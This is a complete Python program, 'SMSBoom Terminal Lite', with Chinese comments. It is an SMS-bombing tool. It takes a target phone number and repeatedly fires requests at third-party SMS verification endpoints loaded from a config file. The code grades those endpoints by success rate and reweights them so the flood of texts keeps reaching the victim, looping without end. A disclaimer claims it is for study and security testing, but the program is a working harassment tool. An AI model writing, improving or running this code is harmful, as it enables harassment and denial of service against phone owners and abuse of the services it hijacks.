"""
SMSBoom-Terminal-Lite 重构版 - 抽象化设计
采用面向对象和配置驱动的设计模式
"""

import json
import logging
import os
import random
import re
import sys
import time
from dataclasses import dataclass, field
from enum import Enum
from pathlib import Path
from typing import Dict, List, Optional, Set, Tuple

import requests
import urllib3
from colorama import Fore, Style, init

# 初始化
init(autoreset=True)
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# 所有数据文件都相对于脚本所在目录解析，避免受启动时工作目录影响
BASE_DIR = Path(__file__).resolve().parent
CONFIG_FILE = BASE_DIR / 'interfaces_complete.json'
HEALTH_CACHE_FILE = BASE_DIR / 'interface_health_cache.json'
LOG_FILE = BASE_DIR / 'smsboom.log'
ENV_FILE = BASE_DIR / '.env'

ENV_PATTERN = re.compile(r'\$\{([A-Za-z_][A-Za-z0-9_]*)\}')
RECENT_WINDOW = 20  # 健康评级只看最近 N 次结果


def load_env_file(path: Path = ENV_FILE):
    """加载同目录 .env 文件（KEY=VALUE），不覆盖已存在的系统环境变量"""
    if not path.is_file():
        return
    try:
        for raw in path.read_text(encoding='utf-8').splitlines():
            line = raw.strip()
            if not line or line.startswith('#') or '=' not in line:
                continue
            key, _, value = line.partition('=')
            key = key.strip()
            value = value.strip().strip('"').strip("'")
            if key and key not in os.environ:
                os.environ[key] = value
    except OSError as e:
        logging.getLogger(__name__).warning(f"加载 .env 失败: {e}")


def expand_env(value: str, missing: Optional[Set[str]] = None) -> str:
    """展开 ${VAR} 环境变量；缺失时返回空串并记入 missing"""
    def _replace(match: re.Match) -> str:
        name = match.group(1)
        env_value = os.environ.get(name)
        if env_value is None:
            if missing is not None:
                missing.add(name)
            return ''
        return env_value

    return ENV_PATTERN.sub(_replace, value)


load_env_file()

# 配置日志 - 只写入文件,不输出到控制台(避免干扰进度条)
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    handlers=[
        logging.FileHandler(LOG_FILE, encoding='utf-8')
    ]
)
logger = logging.getLogger(__name__)


class RequestMethod(Enum):
    """HTTP请求方法枚举"""
    GET = "GET"
    POST = "POST"
    PUT = "PUT"
    DELETE = "DELETE"


class ContentType(Enum):
    """内容类型枚举"""
    JSON = "application/json"
    FORM = "application/x-www-form-urlencoded"
    TEXT = "text/plain"


@dataclass
class SMSInterface:
    """短信接口配置类"""
    name: str                          # 接口名称
    url: str                          # 请求URL
    method: RequestMethod = RequestMethod.POST  # 请求方法
    headers: Dict[str, str] = field(default_factory=dict)  # 请求头
    params: Dict[str, str] = field(default_factory=dict)   # URL参数
    data_template: Optional[str] = None  # 数据模板（支持{phone}占位符）
    content_type: ContentType = ContentType.JSON  # 内容类型
    timeout: int = 5                  # 超时时间
    enabled: bool = True              # 是否启用
    weight: int = 1                   # 权重（调用次数）
    retries: int = 0                  # 连接类错误重试次数
    verify_tls: bool = True           # 是否校验 TLS 证书

    def missing_env_vars(self) -> List[str]:
        """返回配置中引用但当前环境缺失的环境变量名"""
        missing: Set[str] = set()
        for text in (self.url, json.dumps(self.headers, ensure_ascii=False),
                     json.dumps(self.params, ensure_ascii=False), self.data_template or ''):
            expand_env(text, missing)
        return sorted(name for name in missing if not os.environ.get(name))

    @staticmethod
    def _normalize_json_template(tmpl: str) -> str:
        """将各种 JSON 模板格式归一化为可解析的 JSON 字符串"""
        s = tmpl.strip()
        # 1. ""{{...}}""  →  {...}   (双引号包裹 + 双花括号转义)
        if s.startswith('""') and s.endswith('""') and len(s) >= 4:
            s = s[2:-2].replace('{{', '{').replace('}}', '}')
        # 2. {{...}}  →  {...}        (仅双花括号转义)
        elif s.startswith('{{') and s.endswith('}}') and len(s) >= 4:
            s = s.replace('{{', '{').replace('}}', '}')
        return s

    @staticmethod
    def _normalize_url(url: str) -> str:
        """合并路径部分重复的斜杠（保留 scheme://）"""
        if '://' not in url:
            return url
        scheme, rest = url.split('://', 1)
        if '/' not in rest:
            return url
        host, path = rest.split('/', 1)
        path = re.sub(r'/{2,}', '/', path.lstrip('/'))
        return f"{scheme}://{host}/{path}" if path else f"{scheme}://{host}"

    def build_request(self, phone: str) -> Dict:
        """构建请求参数"""
        url = self._normalize_url(expand_env(self.url))
        # 展开环境变量后再替换 {phone}，避免其他花括号触发 KeyError
        if '{phone}' in url:
            try:
                url = url.format(phone=phone)
            except (KeyError, ValueError):
                url = url.replace('{phone}', phone)

        headers = {k: expand_env(str(v)) for k, v in self.headers.items()}
        # 由 requests 根据实际请求体自动计算，手动传入会与实际长度不一致
        for auto_header in ('Content-Length', 'content-length'):
            headers.pop(auto_header, None)

        request_config = {
            'url': url,
            'headers': headers,
            'timeout': self.timeout,
            'verify': self.verify_tls,
        }

        # 处理URL参数
        if self.params:
            params = {}
            for k, v in self.params.items():
                value = expand_env(str(v))
                params[k] = value.replace('{phone}', phone) if '{phone}' in value else value
            request_config['params'] = params

        # 处理请求体
        if self.data_template:
            data_str = expand_env(self.data_template).replace('{phone}', phone)

            if self.content_type == ContentType.JSON:
                normalized = self._normalize_json_template(data_str)
                try:
                    request_config['json'] = json.loads(normalized)
                except json.JSONDecodeError:
                    # 回退：尝试解析原始替换结果
                    try:
                        request_config['json'] = json.loads(data_str)
                    except json.JSONDecodeError as e:
                        logger.debug(f"{self.name} JSON解析失败: {e}")
                        request_config['data'] = data_str
            else:
                request_config['data'] = data_str

        return request_config

    def send(self, phone: str) -> bool:
        """发送短信请求（仅连接类错误按 retries 重试）"""
        last_error: Optional[Exception] = None
        for attempt in range(self.retries + 1):
            try:
                config = self.build_request(phone)
                method_func = getattr(requests, self.method.value.lower())
                response = method_func(**config)
                success = self._evaluate_response(response)
                logger.debug(f"{self.name}: HTTP {response.status_code} -> {'成功' if success else '失败'}")
                return success
            except requests.RequestException as e:
                last_error = e
                if attempt < self.retries:
                    time.sleep(min(0.5 * (attempt + 1), 2.0))

        logger.error(f"{self.name} 请求失败: {last_error}")
        return False

    @classmethod
    def _evaluate_response(cls, response) -> bool:
        """HTTP 状态 + 响应体业务码综合判定是否成功"""
        if response.status_code not in (200, 201, 204):
            return False
        try:
            body = response.json()
        except ValueError:
            return True
        return cls._is_business_success(body)

    @staticmethod
    def _is_business_success(body) -> bool:
        """保守的业务成功判定：仅在响应体给出明确失败信号时判为失败"""
        if not isinstance(body, dict):
            return True
        for key in ('success', 'ok', 'result', 'state'):
            value = body.get(key)
            if isinstance(value, bool) and value is False:
                return False
        for key in ('code', 'status', 'errcode', 'errCode', 'ret', 'retcode', 'resultCode'):
            if key not in body:
                continue
            value = body[key]
            if isinstance(value, bool):
                if value is False:
                    return False
            elif isinstance(value, int):
                if value not in (0, 1, 200):
                    return False
            elif isinstance(value, str):
                text = value.strip().lower()
                if text in ('', '0', '1', '200', 'ok', 'success', 'true'):
                    continue
                if re.fullmatch(r'-?\d+', text):
                    if int(text) not in (0, 1, 200):
                        return False
                elif text in ('fail', 'false', 'error'):
                    return False
        for key in ('msg', 'message', 'errmsg', 'errMsg', 'tip'):
            msg = body.get(key)
            if not isinstance(msg, str):
                continue
            lowered = msg.lower()
            failed = any(word in msg for word in ('失败', '错误', '异常', '频繁', '限制', '非法', '无效')) or \
                any(word in lowered for word in ('fail', 'error', 'invalid', 'limit', 'frequent', 'denied'))
            if failed and '成功' not in msg and 'success' not in lowered:
                return False
        return True


class InterfaceGrade(Enum):
    """接口等级枚举"""
    A = "A"  # 优秀: 成功率 >= 70%
    B = "B"  # 良好: 成功率 >= 40%
    C = "C"  # 一般: 成功率 >= 15%
    D = "D"  # 差: 成功率 < 15%


@dataclass
class HealthStatus:
    """接口健康状态"""
    name: str
    success_count: int = 0
    fail_count: int = 0
    structurally_valid: bool = True   # 结构是否有效
    last_success: bool = False        # 最近一次是否成功
    consecutive_fails: int = 0        # 连续失败次数
    grade: InterfaceGrade = InterfaceGrade.B
    dynamic_weight: float = 1.0       # 动态权重乘数
    recent_results: List[bool] = field(default_factory=list)  # 最近结果窗口

    @property
    def total_count(self) -> int:
        return self.success_count + self.fail_count

    @property
    def recent_success_rate(self) -> float:
        if not self.recent_results:
            return 0.0
        return sum(1 for r in self.recent_results if r) / len(self.recent_results) * 100

    @property
    def success_rate(self) -> float:
        """评级/展示用成功率：优先取最近窗口，无窗口数据时退回累计值"""
        if self.recent_results:
            return self.recent_success_rate
        return (self.success_count / self.total_count * 100) if self.total_count > 0 else 0.0


class InterfaceHealthManager:
    """接口健康管理器 - 探活、评级、动态调度、持久化"""

    GRADE_WEIGHTS = {
        InterfaceGrade.A: 3.0,
        InterfaceGrade.B: 1.5,
        InterfaceGrade.C: 0.5,
        InterfaceGrade.D: 0.0,   # D 级自动禁用
    }
    CONSECUTIVE_FAIL_LIMIT = 3   # 连续失败达到该次数时降级观察

    GRADE_COLORS = {
        InterfaceGrade.A: Fore.GREEN,
        InterfaceGrade.B: Fore.CYAN,
        InterfaceGrade.C: Fore.YELLOW,
        InterfaceGrade.D: Fore.RED,
    }

    def __init__(self):
        self.health_data: Dict[str, HealthStatus] = {}
        self._load_cache()

    # ---------- 持久化 ----------

    def _load_cache(self):
        """从缓存文件加载健康数据"""
        cache_path = Path(HEALTH_CACHE_FILE)
        if not cache_path.exists():
            logger.info("未找到健康缓存，将使用初始状态")
            return
        try:
            with open(cache_path, 'r', encoding='utf-8') as f:
                data = json.load(f)
            for name, info in data.get('interfaces', {}).items():
                status = HealthStatus(
                    name=name,
                    success_count=int(info.get('success_count', 0)),
                    fail_count=int(info.get('fail_count', 0)),
                    structurally_valid=info.get('structurally_valid', True),
                    last_success=info.get('last_success', False),
                    consecutive_fails=int(info.get('consecutive_fails', 0)),
                    recent_results=[bool(x) for x in info.get('recent_results', [])][-RECENT_WINDOW:],
                )
                self._recalculate_grade(status)
                self.health_data[name] = status
            logger.info(f"从缓存加载了 {len(self.health_data)} 个接口的健康数据")
        except (json.JSONDecodeError, IOError, TypeError, ValueError) as e:
            logger.warning(f"加载健康缓存失败: {e}")
            self.health_data = {}

    def save_cache(self):
        """保存健康数据到缓存文件"""
        data = {
            'last_updated': time.strftime('%Y-%m-%d %H:%M:%S'),
            'total_interfaces': len(self.health_data),
            'interfaces': {}
        }
        for name, status in self.health_data.items():
            data['interfaces'][name] = {
                'success_count': status.success_count,
                'fail_count': status.fail_count,
                'success_rate': round(status.success_rate, 1),
                'grade': status.grade.value,
                'structurally_valid': status.structurally_valid,
                'last_success': status.last_success,
                'consecutive_fails': status.consecutive_fails,
                'dynamic_weight': round(status.dynamic_weight, 2),
                'recent_results': status.recent_results,
            }
        try:
            with open(HEALTH_CACHE_FILE, 'w', encoding='utf-8') as f:
                json.dump(data, f, ensure_ascii=False, indent=2)
            logger.info(f"健康数据已保存到 {HEALTH_CACHE_FILE}")
        except IOError as e:
            logger.error(f"保存健康缓存失败: {e}")

    # ---------- 评级 ----------

    def _get_or_create(self, name: str) -> HealthStatus:
        """获取或创建接口健康状态"""
        if name not in self.health_data:
            self.health_data[name] = HealthStatus(name=name)
        return self.health_data[name]

    @staticmethod
    def _recalculate_grade(status: HealthStatus):
        """根据最近成功率重新计算等级和动态权重"""
        if not status.structurally_valid:
            status.grade = InterfaceGrade.D
            status.dynamic_weight = 0.0
            return
        if status.total_count == 0 and not status.recent_results:
            status.grade = InterfaceGrade.B
            status.dynamic_weight = InterfaceHealthManager.GRADE_WEIGHTS[InterfaceGrade.B]
            return
        rate = status.recent_success_rate if status.recent_results else status.success_rate
        if rate >= 70:
            status.grade = InterfaceGrade.A
        elif rate >= 40:
            status.grade = InterfaceGrade.B
        elif rate >= 15:
            status.grade = InterfaceGrade.C
        else:
            status.grade = InterfaceGrade.D
        # 连续失败达到阈值时降级观察，避免历史成功率掩盖当前不可用
        if status.consecutive_fails >= InterfaceHealthManager.CONSECUTIVE_FAIL_LIMIT and \
                status.grade in (InterfaceGrade.A, InterfaceGrade.B):
            status.grade = InterfaceGrade.C
        status.dynamic_weight = InterfaceHealthManager.GRADE_WEIGHTS[status.grade]

    # ---------- 智能权重 ----------

    def get_smart_weighted_tasks(self, interfaces: List[SMSInterface]) -> List[SMSInterface]:
        """获取智能权重任务列表（结合配置权重和健康权重）"""
        tasks = []
        for iface in interfaces:
            if not iface.enabled:
                continue
            status = self._get_or_create(iface.name)
            # 结构无效或动态权重为 0（D 级）的接口不参与调度
            if not status.structurally_valid or status.dynamic_weight <= 0:
                continue
            # 计算有效权重: 配置权重 * 动态健康权重
            effective_weight = max(1, int(round(iface.weight * status.dynamic_weight)))
            tasks.extend([iface] * effective_weight)
        return tasks

    # ---------- 探活 ----------

    @staticmethod
    def _check_interface_structure(iface: SMSInterface) -> Tuple[bool, str]:
        """检查接口结构有效性（不发网络请求）"""
        # 0. 环境变量检查（凭据/模板中引用了未配置的 ${VAR}）
        missing = iface.missing_env_vars()
        if missing:
            return False, f"缺少环境变量: {', '.join(missing[:3])}" + (" 等" if len(missing) > 3 else "")

        # 1. URL 检查
        if not iface.url or not iface.url.startswith(('http://', 'https://')):
            return False, "URL无效"

        has_phone_url = '{phone}' in iface.url
        has_phone_params = any('{phone}' in str(v) for v in iface.params.values())
        tmpl = (iface.data_template or '').strip()

        # 2. 数据模板检查
        if tmpl:
            if iface.content_type == ContentType.JSON:
                normalized = SMSInterface._normalize_json_template(tmpl)
                test_data = normalized.replace('{phone}', '13800138000')
                try:
                    json.loads(test_data)
                except json.JSONDecodeError:
                    return False, f"JSON模板无效: {tmpl[:40]}"
            elif iface.content_type == ContentType.FORM:
                if len(tmpl) <= 1 or tmpl in ('{', ',', '{phone}'):
                    return False, f"表单模板无效: {tmpl[:40]}"
            else:
                if len(tmpl) <= 1:
                    return False, "数据模板内容不足"

            # 模板既不带 {phone}，URL/参数也没带，目标号码不会发出去
            if not (has_phone_url or has_phone_params or '{phone}' in tmpl):
                return False, "模板与URL均未包含 {phone} 占位符"
        else:
            # 3. 无模板的 GET 请求，URL 或参数里应包含 phone 占位符
            if not (has_phone_url or has_phone_params):
                return False, "无数据模板且URL无phone参数"

        return True, "OK"

    def run_health_probe(self, interfaces: List[SMSInterface]) -> Dict[str, bool]:
        """接口结构校验（本地静态检查，不发网络请求）"""
        enabled = [iface for iface in interfaces if iface.enabled]
        total = len(enabled)
        if total == 0:
            print(f"\n{Fore.YELLOW}⚠️  没有启用的接口，跳过结构校验{Style.RESET_ALL}\n")
            return {}

        passed, failed = 0, 0
        for iface in enabled:
            valid, msg = self._check_interface_structure(iface)
            status = self._get_or_create(iface.name)
            status.structurally_valid = valid
            if not valid:
                logger.info(f"接口结构校验未通过: {iface.name} - {msg}")
            self._recalculate_grade(status)
            if valid:
                passed += 1
            else:
                failed += 1

        # 仅输出汇总结果
        print(f"\n{Fore.CYAN}{'─'*50}")
        print(f"{Fore.YELLOW}🔍 接口结构校验{Style.RESET_ALL}  "
              f"{Fore.GREEN}✓ 可用: {passed}{Style.RESET_ALL}  "
              f"{Fore.RED}✗ 无效: {failed}{Style.RESET_ALL}  "
              f"({(passed/total*100):.1f}%)")
        print()

        self.save_cache()
        return {iface.name: self._get_or_create(iface.name).structurally_valid for iface in enabled}

    # ---------- 运行时记录 ----------

    def record_result(self, iface_name: str, success: bool):
        """记录单次请求结果"""
        status = self._get_or_create(iface_name)
        if success:
            status.success_count += 1
            status.consecutive_fails = 0
            status.last_success = True
        else:
            status.fail_count += 1
            status.consecutive_fails += 1
            status.last_success = False
        status.recent_results.append(bool(success))
        if len(status.recent_results) > RECENT_WINDOW:
            status.recent_results = status.recent_results[-RECENT_WINDOW:]
        self._recalculate_grade(status)

    def update_after_round(self, results: List[Tuple[str, bool]]):
        """每轮结束后批量更新并持久化"""
        for name, success in results:
            self.record_result(name, success)
        self.save_cache()

    # ---------- 报告 ----------

    def print_health_report(self):
        """打印接口健康报告"""
        if not self.health_data:
            print(f"{Fore.YELLOW}暂无健康数据{Style.RESET_ALL}")
            return

        grade_counts = {g: 0 for g in InterfaceGrade}
        for status in self.health_data.values():
            grade_counts[status.grade] += 1

        print(f"\n{Fore.CYAN}{'─'*50}")
        print(f"{Fore.YELLOW}📊 接口健康报告{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'─'*50}")
        for grade in InterfaceGrade:
            count = grade_counts[grade]
            color = self.GRADE_COLORS[grade]
            print(f"  {color}[{grade.value}]{Style.RESET_ALL} {count} 个")

        # 按成功率排序展示，过滤掉无效且无调用记录的接口
        sorted_items = sorted(self.health_data.values(), key=lambda s: s.success_rate, reverse=True)
        display_items = [s for s in sorted_items if s.structurally_valid or s.total_count > 0]
        if not display_items:
            print(f"\n  {Fore.YELLOW}暂无有效接口数据{Style.RESET_ALL}")
            return
        print(f"\n  {'接口名称':<25} {'等级':^5} {'成功率':^8} {'成功/总数'}")
        for status in display_items:
            color = self.GRADE_COLORS.get(status.grade, Fore.WHITE)
            print(f"  {status.name:<25} {color}[{status.grade.value}]{Style.RESET_ALL} "
                  f"{status.success_rate:>5.1f}%   "
                  f"{status.success_count}/{status.total_count}")
        print()


class InterfaceManager:
    """接口管理器 - 统一管理所有短信接口"""

    def __init__(self, health_manager: Optional['InterfaceHealthManager'] = None):
        self.interfaces: List[SMSInterface] = []
        self.settings: Dict = {}
        self.health_manager = health_manager
        self._load_interfaces()

    def _load_interfaces(self):
        """加载所有接口配置 - 完全从外部文件加载"""
        config_path = Path(CONFIG_FILE)
        if config_path.exists():
            try:
                self.load_from_config(CONFIG_FILE)
            except (OSError, ValueError, TypeError, KeyError) as e:
                logger.error(f"加载 {config_path.name} 失败: {e}")
                self.interfaces.clear()
            if self.interfaces:
                logger.info(f"✅ 从 {config_path.name} 加载了 {len(self.interfaces)} 个接口")
                return
            logger.warning("⚠️  配置文件未产生任何接口，回退到默认测试接口")
        else:
            logger.warning(f"⚠️  未找到配置文件 {config_path}，使用默认测试接口")
        self._load_default_interfaces()

    def _load_default_interfaces(self):
        """加载默认的最小接口集（仅用于测试）"""
        self.interfaces.append(SMSInterface(
            name="测试接口1",
            url="https://httpbin.org/post",
            headers={"Content-Type": "application/json"},
            data_template='{"phone":"{phone}"}',
            enabled=False  # 默认禁用，需要用户配置真实接口
        ))

    def get_enabled_interfaces(self) -> List[SMSInterface]:
        """获取所有启用的接口"""
        return [iface for iface in self.interfaces if iface.enabled]

    def get_weighted_tasks(self) -> List[SMSInterface]:
        """获取带权重的任务列表（智能调度优先）"""
        if self.health_manager:
            return self.health_manager.get_smart_weighted_tasks(self.interfaces)
        tasks = []
        for iface in self.get_enabled_interfaces():
            tasks.extend([iface] * iface.weight)
        return tasks

    def add_interface(self, interface: SMSInterface):
        """动态添加接口"""
        self.interfaces.append(interface)
        logger.info(f"添加接口: {interface.name}")

    def disable_interface(self, name: str):
        """禁用指定接口"""
        for iface in self.interfaces:
            if iface.name == name:
                iface.enabled = False
                logger.info(f"禁用接口: {name}")
                break

    def load_from_config(self, config_file: str):
        """从配置文件加载接口与运行参数（解析失败会抛出异常，由调用方决定是否回退）"""
        with open(config_file, 'r', encoding='utf-8') as f:
            config = json.load(f)
        if not isinstance(config, dict) or not isinstance(config.get('interfaces'), list):
            raise ValueError("配置文件缺少 interfaces 列表")

        settings = config.get('settings') or {}
        if not isinstance(settings, dict):
            raise ValueError("settings 必须是对象")
        default_timeout = int(settings.get('default_timeout', 5))
        default_retries = max(0, int(settings.get('max_retries', 0)))
        default_verify_tls = bool(settings.get('verify_tls', True))

        loaded: List[SMSInterface] = []
        for idx, iface_config in enumerate(config['interfaces'], start=1):
            try:
                interface = SMSInterface(
                    name=iface_config['name'],
                    url=iface_config['url'],
                    method=RequestMethod(iface_config.get('method', 'POST')),
                    headers=iface_config.get('headers') or {},
                    params=iface_config.get('params') or {},
                    data_template=iface_config.get('data_template'),
                    content_type=ContentType(iface_config.get('content_type', 'application/json')),
                    timeout=int(iface_config.get('timeout', default_timeout)),
                    enabled=bool(iface_config.get('enabled', True)),
                    weight=int(iface_config.get('weight', 1)),
                    retries=max(0, int(iface_config.get('retries', default_retries))),
                    verify_tls=bool(iface_config.get('verify_tls', default_verify_tls)),
                )
            except (KeyError, ValueError, TypeError) as e:
                raise ValueError(f"第 {idx} 个接口配置无效: {e}") from e
            loaded.append(interface)

        if not loaded:
            raise ValueError("interfaces 列表为空")
        self.settings = settings
        self.interfaces.extend(loaded)


class ProgressTracker:
    """进度追踪器"""

    def __init__(self, total: int):
        self.total = total
        self.current = 0
        self.success = 0
        self.failed = 0
        self.progress_width = 30

    def update(self, success: bool):
        """更新进度"""
        self.current += 1
        if success:
            self.success += 1
        else:
            self.failed += 1

    def display(self):
        """显示进度条 - 原地更新不换行"""
        percent = int((self.current / self.total) * 100) if self.total > 0 else 0
        progress = int((self.current / self.total) * self.progress_width) if self.total > 0 else 0

        bar = f"{Fore.GREEN}{'█' * progress}{Fore.RED}{'░' * (self.progress_width - progress)}{Style.RESET_ALL}"

        # 使用 \r 回到行首，\033[K 清除到行尾的内容，避免残留字符
        sys.stdout.write(f"\r\033[K{Fore.CYAN}[{bar}] {percent}% | "
                        f"成功: {Fore.GREEN}{self.success}{Style.RESET_ALL} | "
                        f"失败: {Fore.RED}{self.failed}{Style.RESET_ALL} | "
                        f"任务: {self.current}/{self.total}")
        sys.stdout.flush()

    def reset(self):
        """重置进度"""
        self.current = 0
        self.success = 0
        self.failed = 0


class UIController:
    """用户界面控制器"""

    PHONE_PATTERN = re.compile(r'^1[3-9]\d{9}$')

    @staticmethod
    def print_logo():
        """打印Logo"""
        logo = f"""
{Fore.BLUE}+-----------------------------------+
{Fore.CYAN}|     SMSBoom Terminal Lite v2.3    |
{Fore.BLUE}+-----------------------------------+
{Fore.YELLOW}      抽象化重构版 - 更安全高效
{Style.RESET_ALL}
"""
        print(logo)

    @staticmethod
    def show_disclaimer():
        """显示免责声明"""
        text = (
            "⚠️  免责声明：本工具仅用于学习交流和安全测试\n"
            "请确保使用符合当地法律法规\n"
            "任何滥用行为导致的后果由使用者自行承担\n"
            "感谢上一个项目的作者：https://github.com/MallocPointer/SMSBoom-Terminal"
        )
        print(f"\n{Fore.RED}{Style.BRIGHT}{text}{Style.RESET_ALL}\n")

    @staticmethod
    def clear_screen():
        """清屏"""
        os.system('cls' if os.name == 'nt' else 'clear')

    @staticmethod
    def mask_phone(phone: str) -> str:
        """手机号脱敏显示"""
        if len(phone) < 7:
            return '****'
        return f"{phone[:3]}****{phone[7:]}"

    @staticmethod
    def get_phone_input() -> Optional[str]:
        """获取手机号输入"""
        while True:
            phone = input(f"{Fore.CYAN}请输入目标手机号 (输入q退出): {Style.RESET_ALL}").strip()

            if phone.lower() == 'q':
                return None

            if UIController.PHONE_PATTERN.fullmatch(phone):
                return phone

            print(f"{Fore.RED}✗ 请输入11位有效手机号（1开头，第二位为3-9）{Style.RESET_ALL}")

    @staticmethod
    def confirm_action(target: str) -> bool:
        """确认操作"""
        confirm = input(f"{Fore.YELLOW}即将开始操作，目标: {target}\n确认执行？(y/n): {Style.RESET_ALL}")
        return confirm.strip().lower() == 'y'


class SMSBoomEngine:
    """短信轰炸引擎 - 核心业务逻辑"""

    def __init__(self):
        self.health_manager = InterfaceHealthManager()
        self.interface_manager = InterfaceManager(health_manager=self.health_manager)
        self.ui = UIController()
        self.settings = self.interface_manager.settings
        self.is_running = False
        self._apply_log_level()

    def _apply_log_level(self):
        """应用配置中的日志级别"""
        level = str(self.settings.get('log_level', 'INFO')).upper()
        if level in {'DEBUG', 'INFO', 'WARNING', 'ERROR', 'CRITICAL'}:
            logger.setLevel(level)
            for handler in logger.handlers:
                handler.setLevel(level)

    def start(self):
        """启动程序"""
        try:
            self.ui.clear_screen()
            self.ui.print_logo()
            self.ui.show_disclaimer()

            # 获取手机号
            phone = self.ui.get_phone_input()
            if not phone:
                print(f"{Fore.YELLOW}程序已退出{Style.RESET_ALL}")
                return

            # 确认操作（脱敏展示）
            if not self.ui.confirm_action(UIController.mask_phone(phone)):
                print(f"{Fore.RED}操作已取消{Style.RESET_ALL}")
                return

            # 开始执行
            self._execute_campaign(phone)

        except KeyboardInterrupt:
            self.health_manager.save_cache()
            print(f"\n\n{Fore.RED}⚠️  程序被用户中断（健康数据已保存）{Style.RESET_ALL}")
        except Exception as e:
            logger.error(f"程序异常: {e}")
            print(f"{Fore.RED}✗ 程序错误: {str(e)}{Style.RESET_ALL}")

    def _execute_campaign(self, phone: str):
        """执行短信发送活动"""
        cycle_count = 1
        request_delay = max(0.0, float(self.settings.get('delay_between_requests', 0.05)))
        cycle_delay = max(0, int(self.settings.get('delay_between_cycles', 5)))

        # 启动前运行接口结构校验
        self.health_manager.run_health_probe(self.interface_manager.interfaces)
        input(f"{Fore.CYAN}按 Enter 开始执行...{Style.RESET_ALL}")

        while True:
            self.ui.clear_screen()
            self.ui.print_logo()

            # 显示状态
            print(f"{Fore.CYAN}{'='*50}")
            print(f"{Fore.MAGENTA}📱 目标号码: {UIController.mask_phone(phone)}")
            print(f"{Fore.MAGENTA}🔄 循环次数: {cycle_count}")
            print(f"{Fore.CYAN}{'='*50}{Style.RESET_ALL}\n")

            # 获取智能调度任务列表
            tasks = self.interface_manager.get_weighted_tasks()
            random.shuffle(tasks)

            if not tasks:
                print(f"{Fore.RED}⚠️  没有可用的接口任务！请检查接口配置和健康状态{Style.RESET_ALL}")
                input(f"{Fore.YELLOW}按 Enter 退出...{Style.RESET_ALL}")
                return

            # 创建进度追踪器
            tracker = ProgressTracker(len(tasks))
            round_results: List[Tuple[str, bool]] = []

            start_time = time.time()

            # 执行任务
            for task in tasks:
                success = task.send(phone)
                tracker.update(success)
                tracker.display()
                round_results.append((task.name, success))

                # 小延迟避免过快请求（来自配置 settings.delay_between_requests）
                if request_delay:
                    time.sleep(request_delay)

            # 本轮完成
            elapsed = time.time() - start_time
            success_rate = (tracker.success / tracker.total * 100) if tracker.total else 0.0
            print(f"\n\n{Fore.CYAN}✓ 本轮完成")
            print(f"{Fore.CYAN}⏱️  耗时: {Fore.YELLOW}{elapsed:.2f}秒")
            print(f"{Fore.CYAN}📊 成功率: {Fore.GREEN}{success_rate:.1f}%")

            # 更新健康数据并打印报告
            self.health_manager.update_after_round(round_results)
            self.health_manager.print_health_report()

            print(f"{Fore.CYAN}即将开始下一轮...{Style.RESET_ALL}")

            # 倒计时（来自配置 settings.delay_between_cycles）
            for i in range(cycle_delay, 0, -1):
                sys.stdout.write(f"\r{Fore.YELLOW}⏳ 等待: {i}秒{Style.RESET_ALL} ")
                sys.stdout.flush()
                time.sleep(1)

            cycle_count += 1

    def add_custom_interface(self, config: Dict):
        """添加自定义接口（字段与配置文件保持一致）"""
        interface = SMSInterface(
            name=config['name'],
            url=config['url'],
            method=RequestMethod(config.get('method', 'POST')),
            headers=config.get('headers') or {},
            params=config.get('params') or {},
            data_template=config.get('data_template'),
            content_type=ContentType(config.get('content_type', 'application/json')),
            timeout=int(config.get('timeout', 5)),
            enabled=bool(config.get('enabled', True)),
            weight=int(config.get('weight', 1)),
            retries=max(0, int(config.get('retries', 0))),
            verify_tls=bool(config.get('verify_tls', True)),
        )
        self.interface_manager.add_interface(interface)


def main():
    """主函数"""
    engine = SMSBoomEngine()
    engine.start()


if __name__ == "__main__":
    main()
